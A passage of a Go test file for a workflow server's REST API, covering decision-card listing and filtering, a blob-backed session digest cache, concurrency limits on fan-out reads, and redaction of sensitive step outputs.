			{Address: "merge.main", CanonicalAddress: "merge.main", Kind: "merge", Status: run.StatusWaitingHuman},
			{Address: "worker.dup", CanonicalAddress: "worker.dup", Kind: "worker", Status: run.StatusWaitingHuman},
		},
	}
	backend.runSummaries["run-merge"] = run.RunSummary{RunID: "run-merge", Namespace: "default", Status: run.RunStatusWaitingHuman}
	backend.runTrapCards["merge.main"] = []run.DecisionCard{{
		CardID: "card-trap", RunID: "run-merge", NodeAddr: "merge.main",
		Kind: run.DecisionKindTrapHuman, Status: run.DecisionStatusPending, Question: "approve merge?",
	}}
	backend.runTrapCards["worker.dup"] = []run.DecisionCard{{
		CardID: "card-shared", RunID: "run-merge", NodeAddr: "worker.dup",
		Kind: run.DecisionKindTrapHuman, Status: run.DecisionStatusPending,
	}}
	backend.nodes["run-merge\x00worker.dup"] = &run.GetNodeStateResp{
		RunID: "run-merge", NodeAddr: "worker.dup", Status: run.StatusWaitingHuman,
		DecisionCards: []run.DecisionCard{{
			CardID: "card-shared", RunID: "run-merge", NodeAddr: "worker.dup",
			Kind: run.DecisionKindTrapHuman, Status: run.DecisionStatusPending,
		}},
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	status, body := getNodeDetail(t, ts, "run-merge", "merge.main")
	require.Equal(t, http.StatusOK, status, string(body))
	var mergeDetail server.NodeDetailResponse
	require.NoError(t, json.Unmarshal(body, &mergeDetail))
	require.Len(t, mergeDetail.DecisionCards, 1, "the host trap card must be self-contained: %s", body)
	assert.Equal(t, "card-trap", mergeDetail.DecisionCards[0].CardID)

	status, body = getNodeDetail(t, ts, "run-merge", "worker.dup")
	require.Equal(t, http.StatusOK, status, string(body))
	var dupDetail server.NodeDetailResponse
	require.NoError(t, json.Unmarshal(body, &dupDetail))
	require.Len(t, dupDetail.DecisionCards, 1, "duplicate card ids must be collapsed: %s", body)
	assert.Equal(t, "card-shared", dupDetail.DecisionCards[0].CardID)
}

// countingStore decorates a blob.Store and records Get/Stat calls per key.
type countingStore struct {
	blob.Store
	mu    sync.Mutex
	gets  map[string]int
	stats map[string]int
}

func newCountingStore(inner blob.Store) *countingStore {
	return &countingStore{Store: inner, gets: map[string]int{}, stats: map[string]int{}}
}

func (c *countingStore) Get(ctx context.Context, key string, expectedSHA256 string) (io.ReadCloser, blob.ObjectMeta, error) {
	c.mu.Lock()
	c.gets[key]++
	c.mu.Unlock()
	return c.Store.Get(ctx, key, expectedSHA256)
}

func (c *countingStore) Stat(ctx context.Context, key string) (blob.ObjectMeta, error) {
	c.mu.Lock()
	c.stats[key]++
	c.mu.Unlock()
	return c.Store.Stat(ctx, key)
}

func (c *countingStore) getCount(key string) int {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.gets[key]
}

func (c *countingStore) statCount(key string) int {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.stats[key]
}

func digestLogLine(sessionID string) string {
	return fmt.Sprintf(`{"kind":"assistant_usage","session_role":"worker","round":1,"session_id":%q,"usage":{"input_tokens":10,"output_tokens":2}}`, sessionID) + "\n"
}

func TestSessionRuntimeDigestCacheAvoidsRepeatedBlobReads(t *testing.T) {
	ctx := context.Background()
	var counter *countingStore
	srv, backend, store := newTestServer(t, func(c *server.Config) {
		counter = newCountingStore(c.BlobStore)
		c.BlobStore = counter
	})

	runID, nodeAddr := "run-cache", "worker.a"
	seedSessionNodeDetail(t, backend, runID, nodeAddr, &run.GetNodeStateResp{
		WorkerSession: &run.SessionConfigSummary{Model: "gpt-5"},
	})
	logKey := runner.NodeLogBlobKey(runID, nodeAddr, 2)
	_, err := store.Put(ctx, logKey, strings.NewReader(digestLogLine("work-sess-1")), "")
	require.NoError(t, err)

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	for i := 0; i < 2; i++ {
		status, body := getNodeDetail(t, ts, runID, nodeAddr)
		require.Equal(t, http.StatusOK, status, string(body))
		var detail server.NodeDetailResponse
		require.NoError(t, json.Unmarshal(body, &detail))
		require.NotNil(t, detail.WorkerSession, "worker_session must survive caching: %s", body)
		require.NotNil(t, detail.WorkerSession.Runtime, "runtime digest must survive caching: %s", body)
		assert.Equal(t, "work-sess-1", detail.WorkerSession.Runtime.SessionID)
	}

	assert.Equal(t, 1, counter.getCount(logKey), "an unchanged log must be read exactly once")
	assert.GreaterOrEqual(t, counter.statCount(logKey), 2, "each request must fingerprint the blob")
}

// revisionSwapStore simulates a log rewritten between Stat and Get: Stat reports the revision
// currently on disk while the next Get flips to a different revision and reads that one.
type revisionSwapStore struct {
	blob.Store
	mu       sync.Mutex
	current  string
	next     string
	swapNext bool
}

func (s *revisionSwapStore) meta(content string) blob.ObjectMeta {
	sum := sha256.Sum256([]byte(content))
	return blob.ObjectMeta{SizeBytes: int64(len(content)), SHA256: hex.EncodeToString(sum[:])}
}

func (s *revisionSwapStore) Stat(context.Context, string) (blob.ObjectMeta, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.meta(s.current), nil
}

func (s *revisionSwapStore) Get(context.Context, string, string) (io.ReadCloser, blob.ObjectMeta, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.swapNext {
		s.current = s.next
		s.swapNext = false
	}
	return io.NopCloser(strings.NewReader(s.current)), s.meta(s.current), nil
}

func (s *revisionSwapStore) setCurrent(content string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.current = content
	s.swapNext = false
}

// TestSessionRuntimeCacheUsesGetRevisionFingerprint proves the cache is keyed by the revision
// actually read, not the earlier Stat revision: a rewrite between Stat and Get must never let
// revision B's digest be served for revision A.
func TestSessionRuntimeCacheUsesGetRevisionFingerprint(t *testing.T) {
	contentA := digestLogLine("sess-A")
	contentB := digestLogLine("sess-B")

	swap := &revisionSwapStore{current: contentA, next: contentB, swapNext: true}
	srv, backend, _ := newTestServer(t, func(c *server.Config) {
		swap.Store = c.BlobStore
		c.BlobStore = swap
	})

	runID, nodeAddr := "run-swap", "worker.swap"
	seedSessionNodeDetail(t, backend, runID, nodeAddr, &run.GetNodeStateResp{
		WorkerSession: &run.SessionConfigSummary{Model: "gpt-5"},
	})

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	// Stat sees A, Get flips to B and reads B: the cached digest must be B's.
	_, body := getNodeDetail(t, ts, runID, nodeAddr)
	var first server.NodeDetailResponse
	require.NoError(t, json.Unmarshal(body, &first))
	require.NotNil(t, first.WorkerSession)
	require.NotNil(t, first.WorkerSession.Runtime)
	assert.Equal(t, "sess-B", first.WorkerSession.Runtime.SessionID)

	// Revision A is current again; a digest cached under A's fingerprint would wrongly return B.
	swap.setCurrent(contentA)
	_, body = getNodeDetail(t, ts, runID, nodeAddr)
	var second server.NodeDetailResponse
	require.NoError(t, json.Unmarshal(body, &second))
	require.NotNil(t, second.WorkerSession)
	require.NotNil(t, second.WorkerSession.Runtime)
	assert.Equal(t, "sess-A", second.WorkerSession.Runtime.SessionID,
		"a stale revision-B digest must never be served for revision A")
}

func TestSessionRuntimeCacheInvalidatesOnBlobGrowth(t *testing.T) {
	ctx := context.Background()
	srv, backend, store := newTestServer(t, nil)

	runID, nodeAddr := "run-grow", "worker.grow"
	seedSessionNodeDetail(t, backend, runID, nodeAddr, &run.GetNodeStateResp{
		WorkerSession: &run.SessionConfigSummary{Model: "gpt-5"},
	})
	logKey := runner.NodeLogBlobKey(runID, nodeAddr, 2)
	_, err := store.Put(ctx, logKey, strings.NewReader(digestLogLine("work-sess-1")), "")
	require.NoError(t, err)

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	_, body := getNodeDetail(t, ts, runID, nodeAddr)
	var first server.NodeDetailResponse
	require.NoError(t, json.Unmarshal(body, &first))
	require.NotNil(t, first.WorkerSession)
	require.NotNil(t, first.WorkerSession.Runtime)
	assert.Equal(t, "work-sess-1", first.WorkerSession.Runtime.SessionID)

	_, err = store.Put(ctx, logKey, strings.NewReader(digestLogLine("work-sess-1")+digestLogLine("work-sess-2")), "")
	require.NoError(t, err)

	_, body = getNodeDetail(t, ts, runID, nodeAddr)
	var second server.NodeDetailResponse
	require.NoError(t, json.Unmarshal(body, &second))
	require.NotNil(t, second.WorkerSession)
	require.NotNil(t, second.WorkerSession.Runtime)
	assert.Equal(t, "work-sess-2", second.WorkerSession.Runtime.SessionID, "a grown log must invalidate the cached digest")
}

func TestGetRunSanitizesNodeAfterSteps(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)

	const secret = "super-secret-after-step-token"
	wire, err := run.EncodeWireValue(cty.StringVal(secret).Mark(golden.SensitiveMark))
	require.NoError(t, err)

	backend.runs["run-sanitize"] = &run.GetRunStateResp{
		RunID:     "run-sanitize",
		Namespace: "default",
		Status:    run.RunStatusRunning,
		Nodes: []run.NodeRunSummary{{
			Address:          "worker.a",
			CanonicalAddress: "worker.a",
			Kind:             "worker",
			Status:           run.StatusRunning,
			AfterSteps: []run.AfterStepRecord{{
				Index:   0,
				Address: "worker.a",
				Kind:    "after",
				Status:  run.StatusSucceeded,
				Output:  &wire,
			}},
		}},
	}
	backend.runSummaries["run-sanitize"] = run.RunSummary{RunID: "run-sanitize", Namespace: "default", Status: run.RunStatusRunning}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	_, body := doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-sanitize", "")
	assert.NotContains(t, string(body), secret, "a sensitive after-step output must never leak from run detail")

	_, revealed := doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-sanitize?reveal_sensitive=true", "")
	assert.Contains(t, string(revealed), secret, "reveal_sensitive must expose the plaintext")

	_, again := doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-sanitize", "")
	assert.NotContains(t, string(again), secret, "sanitizing must not mutate the backend-owned run state")
}

// --- 076b acceptance: 100-run badge, partial fan-out, 16 MB log -------------

func TestListDecisionsHundredRunBadgeMatchesFullPayload(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)

	// 97 terminal runs still holding stale pending cards plus 3 active runs: the badge must
	// prune the 97 and return the same card set with and without count_only.
	var activeIDs []string
	for i := 0; i < 97; i++ {
		id := fmt.Sprintf("run-terminal-%02d", i)
		status := run.RunStatusSucceeded
		if i%2 == 1 {
			status = run.RunStatusFailed
		}
		seedDecisionRun(backend, id, status, pendingBadgeCard(id, "card-"+id))
	}
	activeStatuses := []run.RunStatus{run.RunStatusRunning, run.RunStatusWaitingHuman, run.RunStatusPaused}
	for i, status := range activeStatuses {
		id := fmt.Sprintf("run-active-%02d", i)
		activeIDs = append(activeIDs, id)
		seedDecisionRun(backend, id, status, pendingBadgeCard(id, "card-"+id))
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	fetch := func(path string) (int, []byte) {
		resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, path))
		require.NoError(t, err)
		raw, err := io.ReadAll(resp.Body)
		require.NoError(t, err)
		_ = resp.Body.Close()
		return resp.StatusCode, raw
	}

	status, raw := fetch("/api/v1/decisions?status=PENDING&count_only=true")
	require.Equal(t, http.StatusOK, status, string(raw))
	var badge map[string]json.RawMessage
	require.NoError(t, json.Unmarshal(raw, &badge))
	require.Len(t, badge, 1, "count_only must serialize only the count: %s", raw)
	assert.JSONEq(t, `3`, string(badge["count"]))
	require.Len(t, backend.decisionRunIDs, 3, "only active runs may be queried: %v", backend.decisionRunIDs)
	assert.ElementsMatch(t, activeIDs, backend.decisionRunIDs)

	backend.mu.Lock()
	backend.decisionRunIDs = nil
	backend.decisionCalls = nil
	backend.mu.Unlock()

	status, raw = fetch("/api/v1/decisions?status=PENDING")
	require.Equal(t, http.StatusOK, status, string(raw))
	var full struct {
		Decisions []run.DecisionCard `json:"decisions"`
	}
	require.NoError(t, json.Unmarshal(raw, &full))
	require.Len(t, full.Decisions, 3, "the non-count payload must carry the same cards: %s", raw)
	var cardIDs []string
	for _, card := range full.Decisions {
		cardIDs = append(cardIDs, card.CardID)
	}
	assert.ElementsMatch(t, []string{"card-run-active-00", "card-run-active-01", "card-run-active-02"}, cardIDs)
	assert.ElementsMatch(t, activeIDs, backend.decisionRunIDs,
		"both response shapes must prune to the same active runs")
}

func TestListDecisionsUnscopedFanOutSkipsFailedRun(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	for i := 0; i < 3; i++ {
		id := fmt.Sprintf("run-fanout-%d", i)
		seedDecisionRun(backend, id, run.RunStatusRunning, pendingBadgeCard(id, "card-"+id))
	}
	backend.mu.Lock()
	backend.decisionErrs["run-fanout-1"] = errors.New("actor unavailable")
	backend.mu.Unlock()

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?status=PENDING"))
	require.NoError(t, err)
	raw, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()

	require.Equal(t, http.StatusOK, resp.StatusCode, "one failing run must not fail the board: %s", raw)
	var full struct {
		Decisions []run.DecisionCard `json:"decisions"`
	}
	require.NoError(t, json.Unmarshal(raw, &full))
	var cardIDs []string
	for _, card := range full.Decisions {
		cardIDs = append(cardIDs, card.CardID)
	}
	assert.ElementsMatch(t, []string{"card-run-fanout-0", "card-run-fanout-2"}, cardIDs,
		"the failed run's cards are skipped while the rest still render")

	// The run-scoped path must still surface the backend failure instead of hiding it.
	resp, err = http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?run_id=run-fanout-1&status=PENDING"))
	require.NoError(t, err)
	_, err = io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()
	assert.NotEqual(t, http.StatusOK, resp.StatusCode, "a run-scoped failure must not look like an empty list")
}

func TestSessionRuntimeDigestCacheHandlesLargeLog(t *testing.T) {
	ctx := context.Background()
	var counter *countingStore
	srv, backend, store := newTestServer(t, func(c *server.Config) {
		counter = newCountingStore(c.BlobStore)
		c.BlobStore = counter
	})

	runID, nodeAddr := "run-biglog", "worker.big"
	seedSessionNodeDetail(t, backend, runID, nodeAddr, &run.GetNodeStateResp{
		WorkerSession: &run.SessionConfigSummary{Model: "gpt-5"},
	})

	// ~16 MB of valid JSONL proves the digest cache still avoids a second full read.
	const targetBytes = 16 << 20
	line := `{"kind":"assistant_usage","session_role":"worker","round":1,"session_id":"big-sess","usage":{"input_tokens":10,"output_tokens":2}}` + "\n"
	var sb strings.Builder
	sb.Grow(targetBytes + len(line))
	for sb.Len() < targetBytes {
		sb.WriteString(line)
	}
	logKey := runner.NodeLogBlobKey(runID, nodeAddr, 2)
	_, err := store.Put(ctx, logKey, strings.NewReader(sb.String()), "")
	require.NoError(t, err)

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	for i := 0; i < 2; i++ {
		status, body := getNodeDetail(t, ts, runID, nodeAddr)
		require.Equal(t, http.StatusOK, status, string(body))
		var detail server.NodeDetailResponse
		require.NoError(t, json.Unmarshal(body, &detail))
		require.NotNil(t, detail.WorkerSession)
		require.NotNil(t, detail.WorkerSession.Runtime)
		assert.Equal(t, "big-sess", detail.WorkerSession.Runtime.SessionID)
	}

	assert.Equal(t, 1, counter.getCount(logKey), "a 16 MB unchanged log must be read exactly once")
	assert.GreaterOrEqual(t, counter.statCount(logKey), 2, "each request must fingerprint the blob")
}

// fanOutGate blocks every ListDecisions call until the test releases it, recording how many run
// reads overlap so the errgroup fan-out bound can be observed instead of merely read from source.
type fanOutGate struct {
	*memBackend

	mu          sync.Mutex
	inFlight    int
	maxInFlight int
	admitted    int

	release chan struct{}
	reached chan struct{}
	once    sync.Once
	ninth   chan struct{}
}

func newFanOutGate(backend *memBackend) *fanOutGate {
	return &fanOutGate{
		memBackend: backend,
		release:    make(chan struct{}),
		reached:    make(chan struct{}),
		ninth:      make(chan struct{}, 1),
	}
}

func (g *fanOutGate) ListDecisions(ctx context.Context, runID string, req *run.ListDecisionsReq) (*run.ListDecisionsResp, error) {
	g.mu.Lock()
	g.inFlight++
	g.admitted++
	now := g.inFlight
	if now > g.maxInFlight {
		g.maxInFlight = now
	}
	g.mu.Unlock()

	if now > decisionFanOutLimitForTest {
		select {
		case g.ninth <- struct{}{}:
		default:
		}
	}
	if now >= decisionFanOutLimitForTest {
		g.once.Do(func() { close(g.reached) })
	}

	<-g.release

	g.mu.Lock()
	g.inFlight--
	g.mu.Unlock()
	return g.memBackend.ListDecisions(ctx, runID, req)
}

// decisionFanOutLimitForTest mirrors the production cap documented in contracts/rest-read-perf.md.
const decisionFanOutLimitForTest = 8

func TestListDecisionsFanOutCapsConcurrentRunReads(t *testing.T) {
	backend := newMemBackend()
	gate := newFanOutGate(backend)
	srv, _, _ := newTestServer(t, func(c *server.Config) {
		c.Backend = gate
	})

	const eligibleRuns = 12
	for i := 0; i < eligibleRuns; i++ {
		id := fmt.Sprintf("run-gated-%02d", i)
		seedDecisionRun(backend, id, run.RunStatusRunning, pendingBadgeCard(id, "card-"+id))
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	type result struct {
		status int
		body   []byte
	}
	done := make(chan result, 1)
	go func() {
		resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?status=PENDING"))
		if err != nil {
			done <- result{status: -1}
			return
		}
		raw, readErr := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if readErr != nil {
			done <- result{status: -1}
			return
		}
		done <- result{status: resp.StatusCode, body: raw}
	}()

	// Hang guard only: it turns a too-small cap into a fast failure instead of a stuck test.
	select {
	case <-gate.reached:
	case <-time.After(5 * time.Second):
		close(gate.release)
		t.Fatalf("fan-out never admitted %d concurrent run reads", decisionFanOutLimitForTest)
	}

	// With every slot held, no ninth read may enter. This window is a liveness guard, never a
	// throughput assertion.
	select {
	case <-gate.ninth:
		close(gate.release)
		t.Fatalf("fan-out admitted more than %d concurrent run reads", decisionFanOutLimitForTest)
	case <-time.After(200 * time.Millisecond):
	}

	gate.mu.Lock()
	admittedWhileSaturated := gate.admitted
	gate.mu.Unlock()
	assert.Equal(t, decisionFanOutLimitForTest, admittedWhileSaturated,
		"exactly the capped number of reads may be in flight while all slots are held")

	close(gate.release)

	var got result
	select {
	case got = <-done:
	case <-time.After(30 * time.Second):
		t.Fatal("decision request did not finish after releasing the fan-out gate")
	}
	require.Equal(t, http.StatusOK, got.status, string(got.body))

	var full struct {
		Decisions []run.DecisionCard `json:"decisions"`
	}
	require.NoError(t, json.Unmarshal(got.body, &full))
	assert.Len(t, full.Decisions, eligibleRuns, "every eligible run must still be queried")

	gate.mu.Lock()
	maxInFlight := gate.maxInFlight
	total := gate.admitted
	gate.mu.Unlock()
	assert.LessOrEqual(t, maxInFlight, decisionFanOutLimitForTest,
		"no more than %d run reads may overlap", decisionFanOutLimitForTest)
	assert.Equal(t, decisionFanOutLimitForTest, maxInFlight,
		"the fan-out must still fill the whole concurrency budget")
	assert.Equal(t, eligibleRuns, total, "all eligible runs must be queried exactly once")

	seen := make(map[string]int, len(backend.decisionRunIDs))
	for _, id := range backend.decisionRunIDs {
		seen[id]++
	}
	assert.Len(t, seen, eligibleRuns)
	for id, n := range seen {
		assert.Equal(t, 1, n, "run %s must be queried exactly once", id)
	}
}

// orderedDecisionBackend pins ListRuns order and lets the test choose the order in which run reads
// complete, so response ordering can be proven independent of backend latency.
type orderedDecisionBackend struct {
	*memBackend

	order   []string
	release map[string]chan struct{}
	done    map[string]chan struct{}
}

func newOrderedDecisionBackend(backend *memBackend, order []string) *orderedDecisionBackend {
	b := &orderedDecisionBackend{
		memBackend: backend,
		order:      order,
		release:    make(map[string]chan struct{}, len(order)),
		done:       make(map[string]chan struct{}, len(order)),
	}
	for _, id := range order {
		b.release[id] = make(chan struct{})
		b.done[id] = make(chan struct{}, 1)
	}
	return b
}

func (b *orderedDecisionBackend) ListRuns(_ context.Context, _ *run.ListRunsReq) (*run.ListRunsResp, error) {
	out := make([]run.RunSummary, 0, len(b.order))
	for _, id := range b.order {
		out = append(out, run.RunSummary{RunID: id, Namespace: "default", Status: run.RunStatusRunning})
	}
	return &run.ListRunsResp{Runs: out}, nil
}

func (b *orderedDecisionBackend) ListDecisions(ctx context.Context, runID string, req *run.ListDecisionsReq) (*run.ListDecisionsResp, error) {
	if gate, ok := b.release[runID]; ok {
		<-gate
	}
	resp, err := b.memBackend.ListDecisions(ctx, runID, req)
	if ch, ok := b.done[runID]; ok {
		ch <- struct{}{}
	}
	return resp, err
}

func TestListDecisionsPreservesRunOrderAcrossConcurrentReads(t *testing.T) {
	backend := newMemBackend()
	// ListRuns order: newest run first, exactly as OperatorActor.ListRuns sorts.
	order := []string{"run-newest", "run-newer", "run-older", "run-oldest"}
	ordered := newOrderedDecisionBackend(backend, order)
	for _, id := range order {
		seedDecisionRun(backend, id, run.RunStatusRunning, pendingBadgeCard(id, "card-"+id))
	}
	srv, _, _ := newTestServer(t, func(c *server.Config) { c.Backend = ordered })

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	type result struct {
		status int
		body   []byte
	}
	done := make(chan result, 1)
	go func() {
		resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?status=PENDING"))
		if err != nil {
			done <- result{status: -1}
			return
		}
		raw, readErr := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if readErr != nil {
			done <- result{status: -1}
			return
		}
		done <- result{status: resp.StatusCode, body: raw}
	}()

	// Every read blocks on entry, so all four are admitted before any completes. Release them in
	// reverse ListRuns order: the slowest run becomes the first, the fastest the last.
	for i := len(order) - 1; i >= 0; i-- {
		close(ordered.release[order[i]])
		select {
		case <-ordered.done[order[i]]:
		case <-time.After(10 * time.Second):
			t.Fatalf("run %s read never completed", order[i])
		}
	}

	var got result
	select {
	case got = <-done:
	case <-time.After(30 * time.Second):
		t.Fatal("decision request did not finish")
	}
	require.Equal(t, http.StatusOK, got.status, string(got.body))

	var full struct {
		Decisions []run.DecisionCard `json:"decisions"`
	}
	require.NoError(t, json.Unmarshal(got.body, &full))
	require.Len(t, full.Decisions, len(order))

	gotIDs := make([]string, 0, len(full.Decisions))
	for _, card := range full.Decisions {
		gotIDs = append(gotIDs, card.CardID)
	}
	// The board order is a total order (priority, blocking_count, created_at, card_id). All four
	// fixture cards tie on the first three keys, so the result must be card_id ascending no matter
	// which concurrent run read resolves first.
	wantIDs := make([]string, 0, len(order))
	for _, id := range order {
		wantIDs = append(wantIDs, "card-"+id)
	}
	sort.Strings(wantIDs)
	assert.Equal(t, wantIDs, gotIDs,
		"cards must keep a deterministic total order even when later runs answer first")
}

// --- 076b edge coverage: status boundaries, count_only normalization, post-filter --

func TestListDecisionsPendingIncludesPausingRun(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	seedDecisionRun(backend, "run-pausing", run.RunStatusPausing, pendingBadgeCard("run-pausing", "card-pausing"))
	seedDecisionRun(backend, "run-paused", run.RunStatusPaused, pendingBadgeCard("run-paused", "card-paused"))
	seedDecisionRun(backend, "run-running", run.RunStatusRunning, pendingBadgeCard("run-running", "card-running"))
	seedDecisionRun(backend, "run-waiting", run.RunStatusWaitingHuman, pendingBadgeCard("run-waiting", "card-waiting"))
	// RUNNING_WORKERS-style non-active state still owning a stale card must be pruned.
	seedDecisionRun(backend, "run-succeeded", run.RunStatusSucceeded, pendingBadgeCard("run-succeeded", "card-succeeded"))

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?status=PENDING&count_only=true"))
	require.NoError(t, err)
	raw, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.JSONEq(t, `{"count":4}`, string(raw))

	assert.ElementsMatch(t,
		[]string{"run-pausing", "run-paused", "run-running", "run-waiting"},
		backend.decisionRunIDs,
		"PAUSING/PAUSED/RUNNING/WAITING_HUMAN runs may still own a pending card; terminal runs are pruned")
}

func TestListDecisionsNonPendingQueryExcludesDeletedRun(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	seedDecisionRun(backend, "run-live", run.RunStatusRunning, pendingBadgeCard("run-live", "card-live"))
	seedDecisionRun(backend, "run-deleted", run.RunStatusDeleted, pendingBadgeCard("run-deleted", "card-deleted"))

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	// An empty status filter keeps the full sweep — but a DELETED run must never be queried.
	resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?status="))
	require.NoError(t, err)
	raw, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.Equal(t, []string{"run-live"}, backend.decisionRunIDs,
		"deleted runs are excluded from every status filter")

	backend.mu.Lock()
	backend.decisionRunIDs = nil
	backend.mu.Unlock()

	resp, err = http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?status=PENDING"))
	require.NoError(t, err)
	raw, err = io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.Equal(t, []string{"run-live"}, backend.decisionRunIDs,
		"deleted runs are excluded from the pending badge too")
}

func TestListDecisionsCountOnlyNormalization(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	seedDecisionRun(backend, "run-norm", run.RunStatusRunning, pendingBadgeCard("run-norm", "card-norm"))

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	cases := []struct {
		query      string
		wantBare   bool
		wantStatus int
	}{
		{query: "count_only=true", wantBare: true},
		{query: "count_only=TRUE", wantBare: true},
		{query: "count_only=TrUe", wantBare: true},
		{query: "count_only=%20true%20", wantBare: true},
		{query: "count_only=false", wantBare: false},
		{query: "count_only=1", wantBare: false},
		{query: "count_only=yes", wantBare: false},
		{query: "count_only=", wantBare: false},
	}

	for _, tc := range cases {
		t.Run(tc.query, func(t *testing.T) {
			resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?"+tc.query))
			require.NoError(t, err)
			raw, err := io.ReadAll(resp.Body)
			require.NoError(t, err)
			_ = resp.Body.Close()
			require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))

			var body map[string]json.RawMessage
			require.NoError(t, json.Unmarshal(raw, &body))
			if tc.wantBare {
				require.Len(t, body, 1, "count_only forms must serialize only the count: %s", raw)
				assert.JSONEq(t, `1`, string(body["count"]))
				_, hasDecisions := body["decisions"]
				assert.False(t, hasDecisions, "count_only must not build the card payload: %s", raw)
				return
			}
			require.Contains(t, body, "decisions", "falsey count_only must return the full payload: %s", raw)
			var cards []run.DecisionCard
			require.NoError(t, json.Unmarshal(body["decisions"], &cards))
			assert.Len(t, cards, 1)
		})
	}
}

func TestListDecisionsFiltersCardsByStatusOnTheServer(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	backend.mu.Lock()
	backend.decisionIgnoreStatus = true // backend returns every status; the handler must filter
	backend.mu.Unlock()

	pending := pendingBadgeCard("run-mixed", "card-pending")
	answered := pendingBadgeCard("run-mixed", "card-answered")
	answered.Status = run.DecisionStatusAnswered
	invalidated := pendingBadgeCard("run-mixed", "card-invalidated")
	invalidated.Status = run.DecisionStatusInvalidated
	seedDecisionRun(backend, "run-mixed", run.RunStatusRunning, pending, answered, invalidated)

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	// Full payload: only the PENDING card may survive the handler's own filter.
	resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?status=PENDING"))
	require.NoError(t, err)
	raw, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	var full struct {
		Decisions []run.DecisionCard `json:"decisions"`
	}
	require.NoError(t, json.Unmarshal(raw, &full))
	require.Len(t, full.Decisions, 1, "non-matching cards must be dropped server-side: %s", raw)
	assert.Equal(t, "card-pending", full.Decisions[0].CardID)

	// The count must agree with the filtered set, not with the raw backend payload.
	resp, err = http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?status=PENDING&count_only=true"))
	require.NoError(t, err)
	raw, err = io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.JSONEq(t, `{"count":1}`, string(raw))
}

// --- 080b Story 1: respond answers passthrough & 400 validation --------------

func TestDecisionRespondPassesStructuredAnswersThrough(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	card := run.DecisionCard{
		CardID:   "card-multi",
		RunID:    "run-ans",
		NodeAddr: "worker.a",
		Kind:     run.DecisionKindRequestDecision,
		Status:   run.DecisionStatusPending,
		Category: session.DecisionCategoryArchitecture,
		Questions: []session.DecisionQuestion{
			{ID: "db", Question: "Which database?", Options: []string{"postgres", "sqlite"}},
			{ID: "auth", Question: "Which auth tiers?", MultiSelect: true, Options: []string{"oauth2", "saml"}},
		},
	}
	seedDecisionRun(backend, "run-ans", run.RunStatusWaitingHuman)
	backend.nodes["run-ans\x00worker.a"] = &run.GetNodeStateResp{
		RunID:         "run-ans",
		NodeAddr:      "worker.a",
		Status:        run.StatusWaitingHuman,
		DecisionCards: []run.DecisionCard{card},
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	body := `{"run_id":"run-ans","node_addr":"worker.a","answers":{` +
		`"db":{"selected_options":["postgres"],"text":"16"},"auth":{"selected_options":["oauth2","saml"],"text":"both tiers"}}}`
	resp, raw := doBoardRequest(t, ts, http.MethodPost, "/api/v1/decisions/card-multi/respond", body)
